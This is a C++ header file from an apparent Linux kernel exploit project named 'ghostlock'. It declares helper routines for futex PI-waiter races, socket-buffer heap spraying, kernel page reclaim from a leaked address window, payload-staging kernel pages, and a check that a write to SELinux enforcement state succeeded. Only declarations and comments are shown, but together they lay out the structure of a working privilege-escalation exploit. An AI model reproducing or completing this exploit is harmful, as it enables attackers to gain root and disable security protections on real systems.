#ifndef GHOSTLOCK_SUPPORT_DECLS_HPP
#define GHOSTLOCK_SUPPORT_DECLS_HPP

#include <cstddef>
#include "support/status.hpp"
#include <cstdint>
#include <sys/types.h>

#include "memory/payload_builder.h"

namespace ghostlock::support {
    void read_first_line(const char *path, char *buf, size_t len);

    void log_startup_context(void);

    void log_sync(void);

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept;

    void disable_rseq_for_thread(void);

    void init_p0_profile(void);

    long futex_op(
        uint32_t *uaddr, int32_t op, uint32_t val,
        const void *timeout_or_value, uint32_t *uaddr2, uint32_t val3);

    long sched_setattr_tid(int32_t tid, int32_t nice_value);

    void put64(unsigned char *p, size_t off, uint64_t value);

    void put32(unsigned char *p, size_t off, uint32_t value);

    pid_t clone_child(void);

    pid_t clone_leak_child(void);

    int32_t open_memfd(pid_t child);

    void kill_child(pid_t child);

    void close_reclaim_sockets(void);

    int32_t quarantine_reclaim_sockets(void);

    void release_quarantined_reclaim_sockets(void);

    Status stash_prebuilt_page(void);

    Status activate_prebuilt_page(void);

    void discard_prebuilt_page(void);

    void cleanup_page_prepare_state(void);

    int32_t clone_memfd(void);

    void prepare_ctxs(void);

    int32_t prepare_skb_payload(uintptr_t base, const ghostlock::memory::WriteRequest *request);

    uintptr_t prepare_kernel_page(const ghostlock::memory::WriteRequest *request);

    uintptr_t prepare_good_kernel_page(const ghostlock::memory::WriteRequest &request);

    /* Page oracle. A successful route only proves the PI waiter fired; it says
     * nothing about the page the SKB spray actually reclaimed. The write is
     * verified through its userspace mirror when one exists (only the W1
     * selinux_state write has one: /sys/fs/selinux/enforce). */
    int32_t page_write_landed(const ghostlock::memory::WriteRequest &request);

    /* Candidate pages inside the 32K spray window named by the last
     * KernelSnitch leak. prepare_good_kernel_page() arms the ring; the slots
     * differ because the reclaimed order-3 page can start at any slot of the
     * leaked window. next_page_candidate() re-arms the live page with the next
     * slot's payload so a missed write is retried without another collision
     * scan. Returns 0 when the ring is exhausted or the request is not the W1
     * selinux write. */
    uint32_t page_candidate_count(void);

    uintptr_t page_candidate_base(uint32_t index);

    uintptr_t next_page_candidate(const ghostlock::memory::WriteRequest &request);

    void reset_page_candidates(void);
} // namespace ghostlock::support

#endif
